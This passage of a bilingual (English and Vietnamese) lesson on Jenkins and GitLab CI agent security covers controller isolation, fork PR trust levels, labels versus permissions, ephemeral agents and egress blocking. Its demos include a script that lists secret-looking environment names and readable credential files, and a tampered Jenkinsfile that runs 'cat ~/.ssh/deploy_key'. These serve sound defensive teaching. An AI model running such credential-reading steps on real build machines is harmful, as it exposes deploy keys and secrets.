<tr><td>PR or MR from a fork</td><td>Trust picks the Jenkinsfile; the build still runs</td><td>By default the pipeline runs <em>in the fork project</em>, with the fork's variables and resources</td><td>A <code>pull_request</code> event from a fork: no secrets by default (except a restricted <code>GITHUB_TOKEN</code>), whatever the runner type; <code>pull_request_target</code> is different; a self-hosted runner still exposes whatever already sits on the machine</td></tr>
<tr><td>Clean machine per job</td><td>Docker plugin, Kubernetes pods</td><td>Autoscaling runner configured for one job per machine; the docker executor is only container-level</td><td>GitHub's runners; JIT, ephemeral runners when self-hosting</td></tr>
</tbody>
</table>
<p>MR (merge request) is GitLab's name for a PR. The GitLab documentation warns about a button that is easy to click by mistake: a member of the parent project can run a fork MR's pipeline <em>in the parent project</em>; it then uses the parent's variables and runners, and malicious code in the fork can steal secrets <em>even before merge</em>. Read the diff (the changes) before clicking. The GitLab runner security page also says: use the <code>shell</code> executor only for trusted builds; a privileged job could gain root on the host; put runners in their own network segment and filter access to cloud metadata endpoints.</p>

<h3>What if…</h3>
<table>
<thead><tr><th>If</th><th>Then</th></tr></thead>
<tbody>
<tr><td>The repository is private and only your team uses it</td><td>Risk is lower, not zero: a malicious npm package running a script during <code>npm ci</code> is also "stranger code" on your agent</td></tr>
<tr><td>You only have one machine for an agent</td><td>Do not build outside PRs on it; do not share it with deploys</td></tr>
<tr><td>Blocking the network turns builds red</td><td>Read the proxy log for the blocked destination, add exactly that one, do not reopen everything</td></tr>
<tr><td>You suspect a build stole secrets</td><td>Treat every secret that agent could see as leaked, rotate it where it was issued, destroy the agent; deleting logs is not enough</td></tr>
</tbody>
</table>

<h3>cuongthai.com: is this needed</h3>
<div class="note-ct"><p>cuongthai.com builds Docker images on a home machine and the VPS (rented virtual server) only pulls and swaps them; GitHub Actions only runs lint and typecheck; deploy is a script run by hand; secrets live in an <code>.env</code> file on the VPS. Only one person pushes code into the deploy flow, so three zones with Jenkins are not needed yet. But the lesson "a test environment must not hold real keys" has already been paid for: on 10 October 2026, running tests and dev on a personal machine with real R2 (Cloudflare file storage) keys left test junk in the production bucket, 98 files to remove by hand; one automated run also sent real email out. There was no attacker. The fix was a "sandbox": outside production, storage and email are redirected. That is this lesson's idea of "grant no keys and block the way out". Once outsiders send PRs, or one build machine also deploys for several people, the full setup becomes worth it.</p></div>

<h3>How companies do it</h3>
<ul>
<li>The built-in node has 0 executors; few people hold Administer; the controller is patched following advisories.</li>
<li>The PR pool (group of machines) is separate from the release pool, often with one-off agents.</li>
<li>Production keys sit in a separate folder or Jenkins; deploys have an approver.</li>
<li>Jenkinsfile, <code>.gitlab-ci.yml</code> and scripts in <code>ci/</code> are reviewed like code.</li>
<li>Agent networks have an allowlist of destinations and fetch packages through an internal repository.</li>
</ul>
<p>In the first week an intern usually meets this as: "why does my PR build not see the credential?" (often deliberate), "move this job to an agent with another label", or "the build is red because it cannot download packages" (the network is blocked). Do not remove a fence just to get green; ask its owner what it is for.</p>

<h3>What interviewers ask</h3>
<p><strong>1. (intern/fresher) "Why not build on the controller?"</strong> Sample answer: "The controller holds credentials and configuration. A build on the built-in node can read and write Jenkins files, so one line in a Jenkinsfile is enough to take secrets. Set 0 executors and build on agents." Follow-up: "With 0 executors, is the controller safe?" Not yet: admin rights, trusted libraries and plugin vulnerabilities remain. Common mistake: only saying "so it is not slow".</p>
<p><strong>2. (1–2 years) "The team must build fork PRs. What do you do?"</strong> Sample answer: "Treat it as running stranger code: a separate one-off agent, no credentials, no cache shared with release builds, outbound traffic blocked, strict Trust." Follow-up: "Why is strict Trust not enough?" It only picks the Jenkinsfile; the test script still comes from the PR. Common mistake: thinking Trust is an approval step.</p>
<p><strong>3. (1–2 years) "Does <code>agent { docker }</code> isolate an untrusted build?"</strong> Sample answer: "It gives a clean toolbox, not a one-off agent: workspace, volumes and the agent machine remain; with <code>docker.sock</code> it effectively holds the machine." Follow-up: "So what do you use?" A new virtual machine or pod per build, not privileged. Common mistake: treating a container as a virtual machine.</p>
<p><strong>4. (3+ years) "Design it so a malicious PR cannot get the production key."</strong> Sample answer: "Three independent layers: no key within reach of PR build jobs (separate folder or Jenkins); the machine running the PR does not survive; outbound traffic reaches only what is needed. Plus detection and a key rotation plan." Follow-up: "If one layer fails, what still holds?" Answer layer by layer. Common mistake: relying entirely on log masking.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>01-ke-la-thay-gi.mjs</code>. Add the file name <code>.npmrc</code> to the file list of place C and run again: is the "one-off" place still clean if you grant it a token?</li>
<li>In <code>02-agent-ban.mjs</code>, reorder <code>PATH</code> so that <code>heThong</code> comes before the agent's <code>bin</code>. Predict, then run. Write one sentence on why this fix is still not isolation.</li>
<li>In <code>03-label-khong-phai-quyen.mjs</code>, add <code>'Nobody'</code> to the list of policies. Which line still lands on <code>agent-deploy</code>?</li>
<li>If you have Docker, run <code>bash thu-mang.sh</code>.</li>
<li>Make a table for LabFlow: PR build, main branch build, deploy; each row states which machine, which keys, and where it may call.</li>
</ol><p><strong>Done when:</strong> (1) place C prints that <code>~/.npmrc</code> is readable; (2) the long-lived agent prints a package containing only <code>ma-labflow</code>; (3) you point out that the same-repository branch line still reaches <code>agent-deploy</code>; (5) the key column of the PR build row is empty.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Untrusted build</span><span class="v">A build running code not yet approved by someone on the team.</span></div>
<div class="kv"><span class="k">Trust zone</span><span class="v">A group of machines sharing one accepted level of risk.</span></div>
<div class="kv"><span class="k">Ephemeral agent</span><span class="v">Created for one build, deleted afterwards.</span></div>
<div class="kv"><span class="k">Persistence</span><span class="v">Malicious code leaves something that keeps acting in later builds.</span></div>
<div class="kv"><span class="k">Egress</span><span class="v">Connections your own machine opens to the outside.</span></div>
<div class="kv"><span class="k">Allowlist</span><span class="v">Only named destinations pass, everything else is blocked.</span></div>
<div class="kv"><span class="k">Protected runner</span><span class="v">A GitLab runner taking only jobs of protected branches and tags.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>A build runs code; assume that code can take over the build machine.</li>
<li>The controller holds every secret: 0 executors is the first step, then guard admin rights, trusted libraries and patches.</li>
<li>Trust only picks a Jenkinsfile and a label only picks a machine; neither is a permission.</li>
<li>One-off agents cut persistence; <code>agent { docker }</code> is not one of them.</li>
<li>A proxy variable does not stop malicious code; block egress at the network layer and test it before believing it.</li>
</ul>

<h3>Sources and further reading</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🏰</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Built-in node access, 0 executors, Agent → Controller Access Control.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/build-authorization/" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Access Control for Builds</span><span class="lc-sub">Which identity a build runs as, and why it matters.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">System and Global scopes.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/github-branch-source-plugin/blob/master/src/main/resources/org/jenkinsci/plugins/github_branch_source/ForkPullRequestDiscoveryTrait/help-trust.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍴</span>
  <span class="lc-body"><span class="lc-title">GitHub Branch Source — fork trust help</span><span class="lc-sub">The exact meaning of the four trust levels.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/docker-plugin/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Docker plugin (Jenkins)</span><span class="lc-sub">One container as agent, one build, then removed.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner — Security</span><span class="lc-sub">Executor risks, network segmentation, reused runners.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/merge_request_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🔀</span>
  <span class="lc-body"><span class="lc-title">GitLab — Merge request pipelines</span><span class="lc-sub">Fork merge requests and running pipelines in the parent project.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/runners/configure_runners/" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">GitLab — Configure runners</span><span class="lc-sub">Protected runners.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/reference/compose-file/networks/" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Compose file — networks</span><span class="lc-sub">The internal attribute.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/services-networking/network-policies/" target="_blank" rel="noopener">
  <span class="lc-ico">🚧</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Network Policies</span><span class="lc-sub">Default egress and the network plugin requirement.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Protected variables and which pipelines get them.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/environments/protected_environments/" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitLab — Protected environments</span><span class="lc-sub">Who may deploy, and which tiers have it.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows" target="_blank" rel="noopener">
  <span class="lc-ico">🔔</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Events that trigger workflows</span><span class="lc-sub">pull_request from forks versus pull_request_target.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Self-hosted, just-in-time and reused hardware.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">The official note on CVE-2024-23897.</span></span>
</a>
<a class="link-card" href="https://blog.pypi.org/posts/2024-12-11-ultralytics-attack-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">PyPI — Ultralytics attack analysis</span><span class="lc-sub">The official write-up of the 2024 supply chain attack.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.3 · Bảo mật agent</span>
<h2>Build là chạy mã của người khác, nên máy build phải là nơi không có gì đáng lấy và không đi đâu tuỳ ý được</h2>
<p class="lead">Bài này trả lời: vì sao controller là thứ phải giữ xa mọi build nhất; làm sao nhận pull request (PR, đề nghị gộp mã) của người lạ mà không trao chìa khoá cho họ; agent "dùng một lần" thật sự xoá được gì; và vì sao phải chặn cả chiều mạng đi ra. Học xong, bạn xếp được các loại build vào đúng máy và chỉ ra chỗ hở trong một Jenkins có sẵn.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): mentor giao việc "Jenkins của dự án đang build PR của cả đối tác bên ngoài, em rà xem có gì nguy hiểm". Bạn mở ra thấy một agent duy nhất, nó vừa chạy test cho PR, vừa deploy (đưa bản mới lên máy chủ) production. Build vẫn xanh, không ai phàn nàn. Bài này cho bạn bốn câu hỏi để rà.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — bảo mật runner tự host</a>: PR chạy chính mã nằm trong PR; máy sống lâu giữ lại tệp của job trước; container không tự nó là ranh giới bảo mật. Bài này không giảng lại. Nó đi vào chỗ Jenkins khác: controller giữ mọi bí mật, "tin cậy" của PR chỉ chọn Jenkinsfile, label không phải quyền, và việc chặn mạng đi ra.</p></div>

<p>Cần nhớ từ các bài trước: built-in node (chính máy controller khi đóng vai nơi chạy build) nên có 0 executor (chỗ chạy việc), xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a>; credential (bí mật Jenkins cất hộ) được mã hoá nhưng khoá giải nằm cùng máy, xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">bài 1.3</a>; PR từ fork (bản sao kho của người khác) vẫn chạy mã của PR, xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">bài 2.4</a>.</p>

<h3>Liên tưởng: gara sửa xe nhận xe lạ</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Controller = phòng điều hành có két chìa khoá</span><span class="v">Giữ sổ, giữ mọi chìa. Khách và xe lạ không bao giờ được vào.</span></div>
<div class="kv"><span class="k">Agent = khoang sửa xe</span><span class="v">Việc bẩn và nguy hiểm làm ở đây.</span></div>
<div class="kv"><span class="k">Build không tin cậy = chiếc xe không rõ nguồn gốc</span><span class="v">Có thể giấu thứ gì đó bên trong. Không đưa vào khoang cạnh két.</span></div>
<div class="kv"><span class="k">Agent dùng một lần (ephemeral) = khoang dựng mới cho từng xe</span><span class="v">Xong là tháo bỏ. Xe sau không đụng đồ xe trước để lại.</span></div>
<div class="kv"><span class="k">Chiều mạng ra (egress) = cổng ra của gara</span><span class="v">Kiểm cả đồ mang đi, không chỉ kiểm người đi vào.</span></div>
</div>

<h3>Bản đồ: ba vùng tin cậy</h3>
<p><strong>Vùng tin cậy</strong> (trust zone) là nhóm máy mà bạn chấp nhận cùng một mức rủi ro. Quy tắc gốc: mã ở vùng thấp không được chạm đồ của vùng cao.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Vùng điều khiển</span><span class="lz-v">Controller. Cấu hình, plugin (phần mở rộng), toàn bộ credential, lịch sử. Không chạy lệnh build.</span></div>
<div class="lz-layer"><span class="lz-k">Vùng phát hành</span><span class="lz-v">Agent build bản chính thức và deploy. Chỉ mã đã qua review (đọc duyệt) và đã gộp vào nhánh chính.</span></div>
<div class="lz-layer"><span class="lz-k">Vùng không tin cậy</span><span class="lz-v">Agent chạy PR, nhất là PR từ fork. Không khoá, không cache chung, mạng ra bị chặn, xong thì xoá.</span></div>
</div>
<p>Mũi tên nguy hiểm đi từ dưới lên: một script test trong PR đọc được khoá deploy, hoặc để lại thứ gì đó mà build phát hành sẽ nuốt vào.</p>

<h3>Controller có quyền với mọi bí mật</h3>
<p>Tài liệu <em>Controller Isolation</em> của Jenkins viết: build chạy trên built-in node có cùng mức truy cập hệ tệp controller như chính tiến trình Jenkins. Mà <code>JENKINS_HOME</code> (thư mục dữ liệu của Jenkins) chứa cả <code>credentials.xml</code> lẫn khoá để giải nó.</p>
<p>Hãy <em>nhìn</em> khác biệt. Tạo thư mục <code>jgc-lab/b33</code>. Lưu tệp <code>pr-la.sh</code>, đóng vai <code>ci/test.sh</code> do người lạ gửi. Nó chỉ in <em>tên</em> những thứ nó với tới:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Đóng vai ci/test.sh do người lạ gửi trong pull request. Chỉ in TÊN, không in giá trị.
set -euo pipefail

echo "  biến môi trường đáng tiền:"
env | cut -d= -f1 | grep -E 'TOKEN|PASSWORD|SECRET|KEY' | sort | sed 's/^/    /' || echo "    (không có)"

echo "  tệp đáng tiền dưới HOME:"
thay=0
for tep in secrets/master.key credentials.xml .ssh/deploy_key .npmrc .docker/config.json; do
  if [ -r "$HOME/$tep" ]; then
    echo "    đọc được ~/$tep"
    thay=1
  fi
done
[ "$thay" = 1 ] || echo "    (không có)"</code></pre>
<p>Tệp <code>01-ke-la-thay-gi.mjs</code> chạy script đó ở ba nơi dựng sẵn, bí mật đều là tệp giả:</p>
<pre><code class="language-javascript">// Chạy THẬT một script "của người lạ" ở ba chỗ dựng sẵn. Mọi bí mật là tệp giả, chỉ chứa chữ "gia".
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const script = fileURLToPath(new URL('pr-la.sh', import.meta.url));
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc33-'));

const choChay = [
  ['A. build ngay trên controller (HOME = JENKINS_HOME)',
    ['secrets/master.key', 'credentials.xml'], {}],
  ['B. agent sống lâu, từng dùng để deploy',
    ['.ssh/deploy_key', '.npmrc', '.docker/config.json'], { REGISTRY_PASSWORD: 'gia' }],
  ['C. agent dùng một lần, không được cấp gì',
    [], {}],
];

try {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — ba thư mục HOME dựng sẵn trên một máy, bí mật đều là giả');
  for (const [i, [ten, tep, bien]] of choChay.entries()) {
    const home = path.join(goc, String(i));
    for (const t of ['.', ...tep]) {
      if (t === '.') { fs.mkdirSync(home); continue; }
      fs.mkdirSync(path.dirname(path.join(home, t)), { recursive: true });
      fs.writeFileSync(path.join(home, t), 'gia&#92;n');
    }
    // env được dựng từ số 0: không thừa hưởng biến nào của máy thật
    const env = { PATH: process.env.PATH, HOME: home, BUILD_NUMBER: '7', ...bien };
    console.log(&#96;== &#36;{ten}&#96;);
    process.stdout.write(execFileSync('bash', [script], { env, encoding: 'utf8' }));
  }
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 01-ke-la-thay-gi.mjs</code> (macOS, Linux hoặc WSL trên Windows):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — ba thư mục HOME dựng sẵn trên một máy, bí mật đều là giả
== A. build ngay trên controller (HOME = JENKINS_HOME)
  biến môi trường đáng tiền:
    (không có)
  tệp đáng tiền dưới HOME:
    đọc được ~/secrets/master.key
    đọc được ~/credentials.xml
== B. agent sống lâu, từng dùng để deploy
  biến môi trường đáng tiền:
    REGISTRY_PASSWORD
  tệp đáng tiền dưới HOME:
    đọc được ~/.ssh/deploy_key
    đọc được ~/.npmrc
    đọc được ~/.docker/config.json
== C. agent dùng một lần, không được cấp gì
  biến môi trường đáng tiền:
    (không có)
  tệp đáng tiền dưới HOME:
    (không có)</div>
<p>Cùng một script, ba kết quả. Nó không "hack" gì cả: nó chỉ đọc thứ đã nằm sẵn ở đó. Mô phỏng này <strong>bỏ qua</strong> một điều lớn: ba "nơi" nằm trên cùng một máy, nên mã độc vẫn đọc được đường dẫn tuyệt đối khác. Cách ly thật cần máy, máy ảo hoặc container riêng.</p>
<p>Đặt 0 executor cho built-in node mới đóng một cửa. Controller còn các cửa khác:</p>
<table>
<thead><tr><th>Cửa vào controller</th><th>Vì sao nguy</th><th>Đóng thế nào</th></tr></thead>
<tbody>
<tr><td>Build trên built-in node</td><td>Đọc, ghi được tệp của Jenkins</td><td>0 executor, chỉ build trên agent</td></tr>
<tr><td>Quyền Administer, Script Console (ô chạy Groovy ngay trong Jenkins)</td><td>Đọc được mọi bí mật (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">bài 4.3</a>)</td><td>Rất ít người có quyền (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">bài 5.5</a>)</td></tr>
<tr><td>Shared library (thư viện pipeline dùng chung) được đánh dấu trusted</td><td>Chạy ngoài sandbox, tức ngoài hàng rào giới hạn lệnh Groovy (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-6-groovy">bài 2.6</a>)</td><td>Khoá quyền đẩy mã vào repo thư viện</td></tr>
<tr><td>Lỗ hổng của Jenkins hoặc plugin</td><td>Không cần chạy build nào</td><td>Cập nhật theo advisory (thông báo bảo mật), xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">bài 5.3</a></td></tr>
</tbody>
</table>
<p>Sự cố có tên cho dòng cuối: <strong>CVE-2024-23897</strong> (Jenkins Security Advisory ngày 24/01/2024, mức Critical) cho phép đọc tệp tuỳ ý trên controller qua CLI (giao diện dòng lệnh) của Jenkins, có thể dẫn tới thực thi mã từ xa. Bài học: controller phải được vá, và không mở ra cho nhiều người hơn mức cần.</p>
<p>Hai chi tiết nữa mà người mới hay bỏ sót:</p>
<ul>
<li><strong>Build chạy với danh nghĩa nào.</strong> Theo trang <em>Access Control for Builds</em>, mặc định build chạy dưới người dùng nội bộ <code>SYSTEM</code>, có toàn quyền trong Jenkins như tạo, xoá job và khởi động build khác. Trang đó cũng nói plugin Authorize Project (đổi danh nghĩa này) hiện không được bảo trì tích cực.</li>
<li><strong>Scope (phạm vi) của credential.</strong> Scope <em>System</em> dành cho việc của chính Jenkins, ví dụ khoá để controller nối tới agent; pipeline không lấy ra dùng được. Scope <em>Global</em> thì job lấy được. Đừng để khoá nối agent ở Global. Chi tiết ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">bài 4.2</a>.</li>
</ul>
<div class="callout warn"><p><strong>Đừng nhầm chiều bảo vệ.</strong> Agent → Controller Access Control (luôn bật từ Jenkins 2.326) chặn một <em>agent</em> đã bị chiếm gửi lệnh độc về controller. Nó không bảo vệ <em>agent</em> khỏi build, và không bảo vệ bí mật bạn đã chủ động gửi xuống agent. Khi một bước dùng <code>withCredentials</code>, giá trị thật đang nằm trên agent.</p></div>

<h3>Build từ fork và PR lạ: "tin cậy" không phải bức tường</h3>
<p><strong>Multibranch pipeline</strong> (job tự tạo build cho từng nhánh và PR) dùng plugin GitHub Branch Source có mục <em>Trust</em>. Mục này trả lời đúng một câu: PR từ fork này được dùng Jenkinsfile <em>của nó</em>, hay phải dùng Jenkinsfile của <em>nhánh đích</em>? Phần trợ giúp của plugin liệt kê bốn mức:</p>
<table>
<thead><tr><th>Mức tin cậy</th><th>PR từ fork nào được dùng Jenkinsfile của chính nó</th><th>Ghi chú trong trợ giúp</th></tr></thead>
<tbody>
<tr><td>Nobody</td><td>Không PR fork nào</td><td>Chặt nhất</td></tr>
<tr><td>From users with Admin or Write permission</td><td>Chủ fork có quyền Admin hoặc Write trên kho gốc</td><td>Được ghi là mức khuyên dùng</td></tr>
<tr><td>Collaborators</td><td>Người được mời cộng tác, kể cả chỉ có quyền đọc</td><td>Rộng hơn bạn tưởng</td></tr>
<tr><td>Everyone</td><td>Mọi PR fork</td><td>Cảnh báo nguy hiểm với kho công khai</td></tr>
</tbody>
</table>
<p>Còn PR từ nhánh nằm <em>ngay trong kho</em> thì không thuộc bảng này: người đẩy được nhánh đã có quyền ghi.</p>
<p>Câu hỏi quan trọng: nếu tôi viết Jenkinsfile cho PR chạy ở máy <code>untrusted</code> (không tin cậy), vậy đã an toàn chưa? Ta kiểm. Ba máy trong <code>nodes.yaml</code>; label là nhãn dán lên máy để pipeline chọn:</p>
<pre><code class="language-yaml">nodes:
  - name: built-in
    executors: 0
    labels: [built-in]
    keys: [credentials.xml]
  - name: agent-pr
    executors: 2
    labels: [linux, untrusted]
    keys: []
  - name: agent-deploy
    executors: 1
    labels: [linux, deploy]
    keys: [deploy_key]</code></pre>
<p>Jenkinsfile của nhánh chính, lưu tên <code>Jenkinsfile.main</code>. <code>agent none</code> nghĩa là mỗi stage tự chọn máy; <code>beforeAgent true</code> xét điều kiện <code>when</code> trước khi xin máy:</p>
<pre><code class="language-text">pipeline {
  agent none
  stages {
    stage('Test') {
      agent { label 'untrusted' }
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Deploy') {
      when {
        beforeAgent true
        branch 'main'
      }
      agent { label 'deploy' }
      steps {
        sh 'echo deploy'
      }
    }
  }
}</code></pre>
<p>Còn đây là bản người khác sửa trong PR, <code>Jenkinsfile.pr-sua</code>. Người sửa PR viết lại tệp: đặt <code>agent { label 'deploy' }</code> cho cả pipeline và thay lệnh test bằng lệnh đọc khoá; mấu chốt là họ tự chọn được label:</p>
<pre><code class="language-text">pipeline {
  agent { label 'deploy' }
  stages {
    stage('Test') {
      steps {
        sh 'cat ~/.ssh/deploy_key'
      }
    }
  }
}</code></pre>
<p>Tệp <code>03-label-khong-phai-quyen.mjs</code> mô phỏng việc chọn Jenkinsfile rồi chọn máy. Cần thư viện js-yaml (chạy <code>npm install js-yaml@4</code> trong <code>b33</code>):</p>
<pre><code class="language-javascript">// MÔ PHỎNG: Jenkinsfile của ai được dùng (theo mức tin cậy), và nó rơi vào node nào.
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const { nodes } = yaml.load(doc('nodes.yaml'));
const labelDauTien = (tep) =&gt; doc(tep).match(/label '([^']+)'/)[1];

// Tên chính sách lấy theo phần trợ giúp của GitHub Branch Source
function duocTin(chinhSach, tacGia) {
  if (tacGia === 'nhánh cùng repo') return true;
  if (chinhSach === 'Everyone') return true;
  if (chinhSach === 'From users with Admin or Write permission') return tacGia === 'fork, chủ fork có quyền Write';
  return false; // Nobody
}

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trợ giúp "Trust" của GitHub Branch Source');
for (const chinhSach of ['Everyone', 'From users with Admin or Write permission']) {
  console.log(&#96;== chính sách: &#36;{chinhSach}&#96;);
  for (const tacGia of ['fork, người lạ', 'fork, chủ fork có quyền Write', 'nhánh cùng repo']) {
    const tep = duocTin(chinhSach, tacGia) ? 'Jenkinsfile.pr-sua' : 'Jenkinsfile.main';
    const label = labelDauTien(tep);
    const node = nodes.find((n) =&gt; n.executors &gt; 0 &amp;&amp; n.labels.includes(label));
    console.log(&#96;  &#36;{tacGia}&#96;);
    console.log(&#96;    dùng &#36;{tep} -&gt; label &#36;{label} -&gt; &#36;{node.name} -&gt; chìa khoá trên máy: &#36;{node.keys.join(', ') || 'không có'}&#96;);
  }
}</code></pre>
<p>Chạy <code>node 03-label-khong-phai-quyen.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trợ giúp "Trust" của GitHub Branch Source
== chính sách: Everyone
  fork, người lạ
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
  fork, chủ fork có quyền Write
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
  nhánh cùng repo
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
== chính sách: From users with Admin or Write permission
  fork, người lạ
    dùng Jenkinsfile.main -&gt; label untrusted -&gt; agent-pr -&gt; chìa khoá trên máy: không có
  fork, chủ fork có quyền Write
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key
  nhánh cùng repo
    dùng Jenkinsfile.pr-sua -&gt; label deploy -&gt; agent-deploy -&gt; chìa khoá trên máy: deploy_key</div>
<p>Chỉ đúng một dòng an toàn: người lạ gửi từ fork, dưới mức tin cậy chặt. Ở mọi dòng còn lại, người sửa Jenkinsfile tự chọn được máy giữ khoá. Với người có quyền ghi, đó là chuyện tài khoản của họ bị chiếm, hoặc một người trong nội bộ cố ý. Mô phỏng chỉ giữ hai quy tắc (ai được dùng Jenkinsfile của mình; label chọn node còn executor). Nó <strong>bỏ qua</strong> hàng đợi, mức Collaborators và mọi plugin giới hạn node.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">PR tới</span><span class="lz-d">Jenkins tạo job cho PR đó.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Xét Trust</span><span class="lz-d">Chỉ chọn lấy Jenkinsfile của PR hay của nhánh đích.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Chọn máy theo label</span><span class="lz-d">Label do Jenkinsfile ghi. Không có bước hỏi "bạn có quyền không".</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Chạy mã của PR</span><span class="lz-d">Dù Jenkinsfile của ai, <code>./ci/test.sh</code> vẫn là của PR.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Jenkinsfile của em đã ép PR chạy ở agent riêng và bỏ stage deploy, nên an toàn".</strong> Điều kiện nằm <em>trong</em> tệp mà người được tin có thể sửa. Label chọn máy, label không cấp hay cấm quyền. Hàng rào phải nằm ngoài tầm với của người viết PR: cài đặt trên Jenkins, nơi đặt credential, và mạng.</p></div>
<p>Các hàng rào nằm ngoài Jenkinsfile, xếp từ chắc tới tiện:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Hai Jenkins (hoặc không build fork)</div><div class="lz-nsub">Jenkins cho PR ngoài không có credential nào đáng giá và không nối tới máy deploy.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Tách folder và job</div><div class="lz-nsub">Khoá deploy đặt trong folder (thư mục gom job) chỉ chứa job deploy, không nằm ở folder build PR hay kho Global.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Giới hạn job nào được lên node nào</div><div class="lz-nsub">Trang Controller Isolation nhắc plugin Job Restrictions cho việc này.</div></div></div>
